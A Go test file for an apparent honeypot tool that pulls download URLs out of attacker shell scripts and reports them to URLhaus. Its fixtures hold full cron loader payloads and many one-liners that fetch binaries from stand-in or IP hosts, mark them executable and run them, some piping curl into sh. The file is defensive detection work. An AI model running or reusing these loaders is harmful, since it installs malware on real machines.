package main

import (
	"context"
	"slices"
	"strings"
	"testing"
	"time"
)

// Two loaders as attackers leave them on the fake Redis, with made-up hosts.
const (
	loaderCase = "\n\n* * * * * for e in /proc/[0-9]*/exe;do case \"$(readlink $e 2>/dev/null)\" in */.srv*) exit 0;;esac;done;A=x64;case \"$(uname -m)\" in aarch64|arm64) A=arm64;;armv*) A=arm7;;mips*) A=mips;;i?86) A=x86;;esac;" +
		"for u in http://files.example.net/bins/$A http://files.example.net:18080/bins/$A http://files.example.net:443/bins/$A;do wget -qO /tmp/.srv $u 2>/dev/null||busybox wget -qO /tmp/.srv $u 2>/dev/null||curl -fsSo /tmp/.srv $u 2>/dev/null;[ -s /tmp/.srv ]&&break;done;chmod 777 /tmp/.srv 2>/dev/null;/tmp/.srv selfrep >/dev/null 2>&1 &\n\n"
	loaderFor = "\n\n* * * * * root (for B in dbgz x86_64 arm8 arm7 arm; do case $B in dbgz)M=0a;; x86_64)M=0b;; arm8)M=0c;; arm7)M=0d;; arm)M=0e;; esac; for P in /etc/cron.d /var/tmp /dev/shm; do X=$P/.ak_$B; " +
		"(wget -T 10 -q --no-check-certificate https://94.102.61.22:7769/larp/$B -O $X || curl -k -m 12 -fsSL https://94.102.61.22:7769/larp/$B -o $X) 2>/dev/null; chmod 777 $X; echo \"$M  $X\" | md5sum -c --status 2>/dev/null && exec $X 94.102.61.22 2>/dev/null; done; done)\n\n"
)

func TestShellVariablesInAddresses(t *testing.T) {
	const h = "http://94.102.61.22/"
	var fromCase []string
	for _, p := range []string{"", ":18080", ":443"} {
		for _, a := range []string{"x64", "arm64", "arm7", "mips", "x86"} {
			fromCase = append(fromCase, "http://files.example.net"+p+"/bins/"+a)
		}
	}
	for text, want := range map[string][]string{
		loaderCase: fromCase,
		loaderFor: {"https://94.102.61.22:7769/larp/dbgz", "https://94.102.61.22:7769/larp/x86_64", "https://94.102.61.22:7769/larp/arm8",
			"https://94.102.61.22:7769/larp/arm7", "https://94.102.61.22:7769/larp/arm"},
		"A=arm7; wget " + h + "$A.sh":                                 {h + "arm7.sh"},
		"A=arm7; wget " + h + "${A}x":                                 {h + "arm7x"},
		"S=94.102.61.22;curl http://$S/x":                             {h + "x"},
		"S='94.102.61.22'\nexport P=\"b\"\nwget \"http://${S}/$P/x\"": {h + "b/x"},
		"A=arm7; wget \"" + h + "\"$A":                                {h + "arm7"},
		"A=arm7; wget " + h + "'b'/\"$A\"":                            {h + "b/arm7"},
		"L=\"a b\"; for x in $L c; do wget " + h + "$x; done":         {h + "a", h + "b", h + "c"},
		"for x in a b\ndo wget " + h + "$x/$x\ndone":                  {h + "a/a", h + "b/b"},
		// what a variable holds is what it held there
		"A=1; wget " + h + "$A; A=2; wget " + h + "n":                       {h + "1", h + "n"},
		"A=1; A=2; wget " + h + "$A":                                        {h + "2"},
		"[ -f /x ] && A=1 || A=2; wget " + h + "$A":                         {h + "1", h + "2"},
		"A=$(uname -m); if [ $A = i686 ]; then A=x86; fi; wget " + h + "$A": {h + "x86"},
		// two of them: only when one does not depend on the other
		"A=1; [ -f /x ] && A=2; for s in 94.102.61.22 94.102.61.23; do wget http://$s/$A; done": {h + "1", h + "2", "http://94.102.61.23/1", "http://94.102.61.23/2"},
		// spaces written another way, not a name
		"wget${IFS}" + h + "x${IFS}-O${IFS}/tmp/x": {h + "x"},
		"wget " + h + "x$IFS-O-":                   {h + "x"},
		// one loop in another, a function, a script in quotes, an escaped sign
		"for s in 94.102.61.22 94.102.61.23; do for a in x y; do wget http://$s/$a; done; done": {h + "x", h + "y", "http://94.102.61.23/x", "http://94.102.61.23/y"},
		"sh -c 'A=arm7; wget " + h + "$A'":                                          {h + "arm7"},
		"sh -c \"A=arm7; wget " + h + "\\$A\"":                                      {h + "arm7"},
		"D=b; dl() { wget " + h + "$D/x; }; dl":                                     {h + "b/x"},
		"export S=94.102.61.22 P=b; curl http://$S/$P/x | sh":                       {h + "b/x"},
		"P=x; F=$P.sh; wget " + h + "$F":                                            {h + "x.sh"},
		"for a in x y; do echo $a; done; wget " + h + "$a":                          {h + "y"},
		"if [ -d /x ]; then A=1; wget " + h + "$A; else A=2; wget " + h + "n$A; fi": {h + "1", h + "n2"},
		"A=old; case $m in a) A=1;; *) A=2;; esac; wget " + h + "$A":                {h + "1", h + "2"},
		"A=old; if [ $m ]; then A=1; else A=2; fi; wget " + h + "$A":                {h + "1", h + "2"},
		"A=old; case $m in a) A=1;; b) A=2;; esac; wget " + h + "$A":                {h + "old", h + "1", h + "2"},
		"A=1 # the first\nwget " + h + "$A":                                         {h + "1"},
		"{\"cmd\":\"wget " + h + "x\",\"b\":\"y\",\"u\":\"" + h + "z\"}":            {h + "x", h + "z"},
		"<a href=\"" + h + "x\"/>":                                                  {h + "x"},
		// plain addresses stay as they were
		"see `" + h + "x`, or (" + h + "y).": {h + "x", h + "y"},
	} {
		if got := publicURLs(text); !slices.Equal(got, want) {
			t.Errorf("%q\n got %q\nwant %q", text, got, want)
		}
	}
}

// A name nobody can complete is shown, and never reported.
func TestIncompleteAddressesAreNotReportable(t *testing.T) {
	const h = "http://94.102.61.22/"
	for _, text := range []string{
		"wget " + h + "$A",
		"wget " + h + "b/x.${A}",
		"wget " + h + "b/x\"$A\"",
		"A=$(uname -m); wget " + h + "$A",
		"A=`uname -m`; wget " + h + "$A",
		"A=; wget " + h + "x$A",
		"A=x; A+=y; wget " + h + "$A",
		"wget " + h + "$A; A=late",
		"dl(){ wget " + h + "$1; }; dl arm7",
		"A=arm7; wget " + h + "${A#a}",
		"wget " + h + "x-$(uname -m)",
		"wget " + h + "x-`uname -m`",
		"for A in *; do wget " + h + "$A; done",
		"wget " + h + "x.{arm7,mips}",
		"for B in a b; do case $B in a) M=1;; b) M=2;; esac; wget " + h + "$B-$M; done", // a-2 is nowhere
		"read A; wget " + h + "$A",
		"A=arm7 sh -c true; wget " + h + "$A",
		"A=arm7; wget '" + h + "$A'",
		"case $m in a) A=1; B=x;; b) A=2; B=y;; esac; wget " + h + "$A/$B",
		"[ $m ] && A=1 && B=x || A=2; B=y; case $m in a) B=z;; esac; wget " + h + "$A/$B",
		"for A in $(ls); do wget " + h + "$A; done",
		"$x = \"a\"; system(\"wget " + h + "$x\")",
		"curl " + h + "x?a=1&A=2; wget " + h + "$A/y",
	} {
		all := publicURLs(text)
		if len(all) == 0 {
			t.Errorf("%q: not shown at all", text)
		}
		for _, u := range all {
			if shareable(u) && u != h+"x?a=1" {
				t.Errorf("%q offers %q", text, u)
			}
		}
	}
}

func TestCompleteAddressesInTheLab(t *testing.T) {
	_, sent, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9")
	b.mu.Lock()
	b.seeURLs("redis", "9.9.9.9", loaderCase)
	b.seeURLs("redis", "9.9.9.8", loaderFor)
	b.seeURLs("redis", "9.9.9.7", "wget http://94.102.61.22/bins/$ARCH")
	views, _ := b.downViews(mustRFC(b.S.URLInfo["http://files.example.net/bins/arm7"].Used))
	b.mu.Unlock()
	if len(views) != 20 {
		t.Fatalf("%d addresses, want 15 and 5", len(views))
	}
	for _, v := range views {
		if strings.Contains(v.URL, "$") || !v.Run || !v.CanSend || v.Typed == "" || !strings.Contains(v.Cmd, v.Typed) {
			t.Errorf("%+v", v)
		}
	}
	if err := b.downSend(context.Background(), "http://files.example.net:443/bins/mips"); err != nil || len(*sent) != 1 || !strings.Contains((*sent)[0], "/bins/mips") {
		t.Error(err, *sent)
	}
	raw := "http://94.102.61.22/bins/$ARCH"
	if v := urlRow(t, b, "9.9.9.7", raw); v.CanSend || !strings.Contains(v.Why, "not complete") {
		t.Errorf("%+v", v)
	}
	if err := b.downSend(context.Background(), raw); err == nil || len(*sent) != 1 {
		t.Error("an incomplete address went out", *sent)
	}
	if _, _, err := b.reportURLhaus("9.9.9.7", []string{raw}); err == nil || len(*sent) != 1 {
		t.Error("an incomplete address went out from the dossier", *sent)
	}
}

// An older version reported the name with the variable in it.
func TestIncompleteReportStaysInTheLab(t *testing.T) {
	b := urlBrain(t, "9.9.9.9", "wget http://94.102.61.22/bins/$ARCH")
	raw := "http://94.102.61.22/bins/$ARCH"
	b.mu.Lock()
	b.S.URLInfo[raw].Sent = b.S.URLInfo[raw].Used
	b.mu.Unlock()
	if v := downRow(t, b, raw); v.State != "sent" || !v.Partial {
		t.Errorf("%+v", v)
	}
}

// The script is an attacker's: whatever it holds, it is read quickly and never stops the brain.
func TestShellReaderSurvivesAnything(t *testing.T) {
	long := strings.Repeat("A=$A$A;", 3000) + "for x in " + strings.Repeat("$A ", 3000) + "; do wget http://94.102.61.22/$x$A; done"
	for _, text := range []string{long, strings.Repeat("(", 5000) + "wget http://94.102.61.22/$A", strings.Repeat("case x in a) ", 3000) + "wget http://94.102.61.22/$A",
		"A=\"; wget http://94.102.61.22/$A", "A=$((; wget http://94.102.61.22/$A", "A=`; wget http://94.102.61.22/$A", "for A in a", "case", "for ", "A=", "wget http://94.102.61.22/$", "wget http://94.102.61.22/\"$"} {
		at := time.Now()
		publicURLs(text)
		if d := time.Since(at); d > 2*time.Second {
			t.Errorf("%.40q took %v", text, d)
		}
	}
}

func FuzzShellReader(f *testing.F) {
	f.Add(loaderCase)
	f.Add(loaderFor)
	f.Add("A=1; [ x ] && A=2 || { read A; }; sh -c \"wget 'http://94.102.61.22/'$A\"")
	f.Fuzz(func(t *testing.T, text string) {
		for _, u := range foundURLs(text) {
			if len(u.As) == 0 || !strings.Contains(text, u.As[0]) {
				t.Errorf("%q is not in the text", u)
			}
		}
	})
}

// An address in a variable is still the address: what is done with it counts.
func TestRunThroughAVariable(t *testing.T) {
	const u = "http://94.102.61.22/b/x"
	for text, want := range map[string]bool{
		"for u in http://9.9.9.9/a " + u + "; do wget -qO /tmp/.s $u; done; chmod 777 /tmp/.s; /tmp/.s": true,
		"U=" + u + "; curl -s ${U} | sh":                                        true,
		"U=\"" + u + "\"; wget \"$U\" -O /tmp/.s && sh /tmp/.s":                 true,
		"for u in " + u + "; do wget -qO /tmp/.s $u; done":                      false,
		"U=" + u + "; wget $U -O /tmp/a; wget $UX -O /tmp/b; sh /tmp/b":         false,
		"for u in http://9.9.9.9/a; do curl $u | sh; done; wget " + u + " -O k": false,
	} {
		if got := urlRuns(text, u); got != want {
			t.Errorf("%q: %v", text, got)
		}
	}
}
